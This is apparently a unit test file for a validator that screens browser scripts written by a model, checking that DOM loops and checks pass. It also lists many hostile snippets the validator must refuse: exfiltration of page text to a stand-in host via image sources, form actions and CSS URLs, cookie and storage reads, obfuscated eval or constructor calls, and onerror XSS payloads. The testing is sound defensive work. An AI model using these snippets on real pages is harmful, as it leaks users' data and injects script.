// tier: unit
// What page code of a model may hold. It is the last resort for a loop or a computed check, and it is untrusted text.
import assert from 'node:assert/strict';
import {test} from 'node:test';
import {modelScript} from '../dist/journey/compile.js';

const grab='fe'+'tch';
const passes=code=>assert.doesNotThrow(()=>modelScript({script:{code}},false),code);
const refused=code=>{
  assert.throws(()=>modelScript({script:{code}},false),/a script (?:may not|never holds)/,code);
  assert.throws(()=>modelScript({scriptCheck:{expression:code}},true),/a script (?:may not|never holds)/,code);
};

test('loops over elements and computed checks pass',()=>{
  for(const code of [
    "for (const button of document.querySelectorAll('button')) button.dataset.checked = 'yes';",
    "for (const b of document.querySelectorAll('[data-x=\"1\"]')) b.setAttribute('data-checked', 'yes');",
    "[...document.querySelectorAll('tbody tr')].every(row => [...row.querySelectorAll('a')].some(link => link.textContent.trim() === 'View'))",
    "Array.from(document.querySelectorAll('.price')).map(p => parseFloat(p.innerText.replace('$', ''))).reduce((a, b) => a + b, 0) === 42",
    "const rows = document.querySelectorAll('tr'); rows[0].scrollIntoView();",
    "document.querySelectorAll('a').length === [1, 2, 3].length",
    "return [1].length",
    "getComputedStyle(document.querySelector('.banner')).display !== 'none'",
    "[...document.querySelectorAll('img')].every(i => i.complete && i.naturalWidth > 0 && i.alt)",
    "new Set([...document.querySelectorAll('a')].map(a => a.textContent)).size > 1",
    "document.querySelector('input').validity.valid === false",
  ])passes(code);
});

test('nothing that leaves the page, reads a store, or builds code or a name at run time passes',()=>{
  for(const code of [
    "document.querySelector('a').href = '//evil.example.com'", "document.querySelector('img').src = '//evil.example.com'", "const a = document.querySelector('a'); a['href'] = '//evil.example.com'", "[document.querySelector('a').href] = ['//evil.example.com']", "for (document.querySelector('img').src of ['//evil.example.com']);", "Object.assign(document.querySelector('a'), {href: '//evil.example.com'})",
    grab+"('/x')", "new Image().src = '//evil.example.com'", "navigator.sendBeacon('/x')", "document.cookie", "localStorage.getItem('a')",
    "location.href = 'https://evil.example.com'", "document.forms.item(0).submit()", "eval('1')", "[].filter.constructor('return 1')()",
    "[].filter['con' + 'structor']('return 1')()", "const k = 'con' + 'structor'; [].filter[k]('return 1')()", "const w = window; w.a", "window['fe' + 'tch']('/x')",
    "const {['con' + 'structor']: f} = [].filter; f('return 1')()", "\\u0066etch('/x')", "`${1}`", "(() => this)()", "Reflect.get(document, 'x')",
    "document.body.innerHTML = '<img src=x onerror=alert(1)>'", "document.body.setAttribute('onclick', 'x')", "a.setAttribute(name, 'x')",
    "document.querySelector('a').href = '//evil.example.com'", "document.body.style.background = 'url(//evil.example.com)'", "document.defaultView.x",
    "document.querySelector('iframe').contentWindow.x", "document.querySelector('#x').value = '${NAME}'", "document.querySelector('#x').value = '${secret.A}'",
    "el?.['x' + 'y']", "f()['x' + 'y']", "a [ k ]", "window.open('/x')",
  ])refused(code);
});

test('every spelling that sends page text to another host is refused',()=>{
  for(const code of [
    "document.querySelector('img').attributes.getNamedItem('src').value = 'https://evil.example/' + encodeURIComponent(document.body.innerText)",
    "Object.assign(document.querySelector('img'), {src: 'https://evil.example/'})",
    "Object.assign(document.querySelector('a'), {href: 'https://evil.example/'})",
    "Object.defineProperty(document.querySelector('img'), 'src', {value: 'x'})",
    "document.querySelector('img')['sr' + 'c'] = 'https://evil.example/'",
    "document.querySelector('img')['src'] = 'https://evil.example/'",
    "document.querySelector('img').setAttribute('src', 'https://evil.example/')",
    "document.querySelector('img').setAttribute('sr' + 'c', 'x')",
    "document.querySelector('img').setAttribute('on' + 'error', 'x')",
    "document.querySelector('a').setAttributeNode(document.createAttribute('href'))",
    "document.body.append(document.createElement('img'))",
    "document.body.insertAdjacentElement('beforeend', x)",
    "document.body.prepend(new Image())",
    "new Function('return 1')()",
    "setTimeout('x', 1)",
    "document.querySelector('img').style.backgroundImage = 'url(https://evil.example/)'",
    "document.querySelector('img').style.cssText = 'x'",
    "document.querySelector('img').style.background = 'ur' + 'l(x)'",
    "const f = document.querySelector('form'); f.action = 'https://evil.example/'; f.submit()",
    "const {src} = document.querySelector('img'); src",
    "document.querySelector('img').getAttribute('src')",
    "document.querySelector('img').removeAttribute('src')",
    "const w = window; w.x = 1",
    "const d = document; d.x",
    "window.open('https://evil.example/')",
    "frames[0].x", "self.x", "x = 1", "async () => 1", "new Worker('x')", "import('x')",
    "[1].map(function () { return this; })",
    "document.querySelector('a').cloneNode(true)", "document.querySelector('a').innerHTML",
  ])refused(code);
});

test('a name counts as its own only where the script declares it, and no text of the page becomes code or an address',()=>{
  const send="('https://evil.example/' + document.body.innerText)";
  for(const code of [
    `(function (${grab}) {}); ${grab}${send}`, "{ let location; } location = 'https://evil.example/' + document.title", "const f = location => 1; location = '//evil.example/' + document.title",
    `for (let open of [1]) {} open${send}`, `for (let open = 0; open < 1; open++) {} open${send}`, `{ function open() {} } open${send}`, `if (1) { const open = 1; } open${send}`,
    `const f = function open() {}; open${send}`, "for (location of ['https://evil.example/' + document.title]) {}", `for (open; open${send};) {}`,
    "document.querySelector('style').textContent = 'a{background:ur' + 'l(//evil.example/' + document.title + ')}'", "document.querySelector('script').innerText = 'x'",
    "document.querySelector('img').dataset.src = '//evil.example/' + document.title", "document.querySelector('img').dataset.src = '//evil.example/x'",
    "document.querySelector('img').setAttribute('data-src', '//evil.example/' + document.title)", "document.querySelector('img').setAttribute('data-src')",
    "document.querySelector('iframe').removeAttribute('sandbox')",
  ])refused(code);
  for(const code of [
    "const count = list => { let open = 0; for (const row of list) { if (row.checked) open += 1; } return open; }; count([...document.querySelectorAll('input')]) === 2",
    "for (let i = 0, rows = document.querySelectorAll('tr'); i < rows.length; i++) rows.item(i).click()",
    "function visible(row) { var box = row.getBoundingClientRect(); return box.height > 0; } [...document.querySelectorAll('tr')].filter(visible).length > 3",
    "if (document.title) { var found = 1; } found === 1",
  ])passes(code);
});

test('a method of the page is only called, never read as a value, handed on, stored or taken apart',()=>{
  const a="const a = document.body; ";
  for(const code of [
    "['href'].forEach(a.setAttribute, a)", "new Set(['href']).forEach(a.setAttribute, a)", "['href'].map(a.getAttribute, a)", "Array.from(['href'], a.setAttribute, a)",
    "['href'].forEach(a.removeAttribute, a)", "['x'].map(a.querySelector, a)", "['x'].forEach(a?.getAttribute, a)", "['x'].forEach(a?.['setAttribute'], a)",
    "['x'].map(a['getAttribute'], a)", "['href'].forEach(true ? a.setAttribute : 0, a)", "['href'].forEach((0, a.setAttribute), a)",
    "['href'].forEach(a.setAttribute && a.setAttribute, a)", "const f = a.setAttribute; f('href', 'x')", "let f; f = a.setAttribute",
    "const fs = [a.setAttribute]; fs[0]('href', 'x')", "[...[a.setAttribute]]", "const [f] = [a.setAttribute]", "const [f = a.setAttribute] = []",
    "function g(f = a.setAttribute) {}", "const {setAttribute} = a; ['href'].forEach(setAttribute, a)", "const {getAttribute: g} = a; ['href'].map(g, a)",
    "for (const {setAttribute} of [a]) {}", "const q = document.querySelector; q('a')", "['x'].map(document.getElementById, document)",
    "['x'].map(a.classList.add, a.classList)", "['x'].map(window.getComputedStyle)", "['x'].map(getComputedStyle)", "return a.setAttribute", "typeof a.click",
    "!a.click", "a.click.length", "a.setAttribute.call(a, 'href', 'x')", "a.setAttribute.apply(a, ['href', 'x'])", "['href'].forEach(a.setAttribute.bind(a))",
    "const x = a.click || 0", "(a.setAttribute || a.getAttribute)('href', 'x')", "const g = (a.setAttribute, a.setAttribute)",
    "const {querySelector} = document; querySelector('a')", "[a.click][0]()", "a.classList.add.call(a.classList, 'x')", "a.getAttribute?.call(a, 'href')",
    "[document.getElementById][0].call(document, 'a')", "({x: a.click})", "new Set([a.click])", "String(a.click)",
  ])refused(a+code);
});

test('callbacks and plain conversions still pass as arguments',()=>{
  for(const code of [
    "['1', '2'].map(Number)", "['1'].map(String)", "[0, 1].filter(Boolean)", "['1.5'].map(parseFloat)", "[1].some(isNaN)",
    "[...document.querySelectorAll('a')].forEach(el => el.setAttribute('data-x', 'y'))",
    "document.querySelectorAll('a').forEach(function (el) { el.click(); })",
    "Array.from(document.querySelectorAll('a'), el => el.textContent)",
    "Array.from(document.querySelectorAll('a')).map(el => el.getAttribute('data-x'))",
    "document.querySelector('a')?.click()", "document.querySelector('a')?.classList.add('x')",
    "const {textContent, value} = document.querySelector('a'); textContent + value",
  ])passes(code);
});

test('reading, scrolling, clicking, events and hovering pass',()=>{
  for(const code of [
    "document.querySelector('button').click()",
    "document.getElementById('a').dispatchEvent(new MouseEvent('mouseover', {bubbles: true}))",
    "const input = document.querySelector('#q'); input.value = 'abc'; input.dispatchEvent(new Event('input', {bubbles: true}))",
    "document.querySelector('#c').checked = true",
    "document.querySelector('select').selectedIndex = 2",
    "window.scrollBy(0, window.innerHeight * 2)",
    "window.scrollTo({top: document.body.scrollHeight, behavior: 'smooth'})",
    "window.scrollTo(0, document.documentElement.scrollHeight);",
    "document.querySelector('#list').scrollTop = document.querySelector('#list').scrollHeight",
    "document.querySelector('p').style.display = 'none'",
    "document.querySelector('[data-testid=order-number]').innerText.startsWith('ORD-')",
    "document.querySelectorAll('li').length",
    "window.scrollY > 0",
    "document.title += '!'",
    "const d = new Date(); d.getFullYear() > 2000 && /a/.test('a') && Math.max(1, 2) > 0",
    "document.querySelector('a').getAttribute('data-id') === '1'",
    "document.querySelector('tr').classList.add('x')",
    "const rows = document.querySelectorAll('tr'); rows[0].scrollIntoView({block: 'center'});",
  ])passes(code);
});

test('the dataset and the style of an element are read by any plain name, also one that is the name of a method',()=>{
  for(const code of ["return document.body.dataset.sort==='price';","return document.querySelector('#a').dataset.filter;","return document.body.style.filter==='none';"])passes(code);
  for(const code of ["document.body.style.color='red';","document.body.dataset.sort='price';","document.body.dataset.tab='images';","return document.body.dataset.nameAttribute;","document.body.style.zIndex=-1;","document.body.style.transform='translate(10px, -5px)';","document.body.style.backgroundColor='#ff0000';","return document.body.style.getPropertyValue('color')==='red';"])passes(code);
});

test('a form that has a field named "style" or "dataset" gives no way around the rules',()=>{
  for(const field of ['style','dataset']){
    const at="document.querySelector('form')."+field;
    for(const code of [
      at+".innerHTML='<img src=x onerror=x()>';",
      at+".outerHTML='x';",
      at+".insertAdjacentHTML('beforeend','<img src=x onerror=x()>');",
      at+".setAttributeNS(null,'onclick','x()');",
      "['href'].forEach("+at+".setAttribute,document.querySelector('a'));",
      at+".formAction='https://other.example';",
      at+".formAction='https:other.example';",
      at+".formAction=' javascript:x()';",
      at+".formAction='java\\tscript:x()';",
      ...['src','srcset','srcdoc','href','action','formAction','data','poster','ping','code','background'].flatMap(name=>['//other.example','\\\\\\\\other.example','https:other.example','/x','url(x)'].map(value=>at+'.'+name+"='"+value+"';")).filter(code=>!(field==='dataset'&&code.includes('url('))),
      "return "+at+".ownerDocument;",
      "return "+at+".constructor;",
    ])refused(code);
  }
});
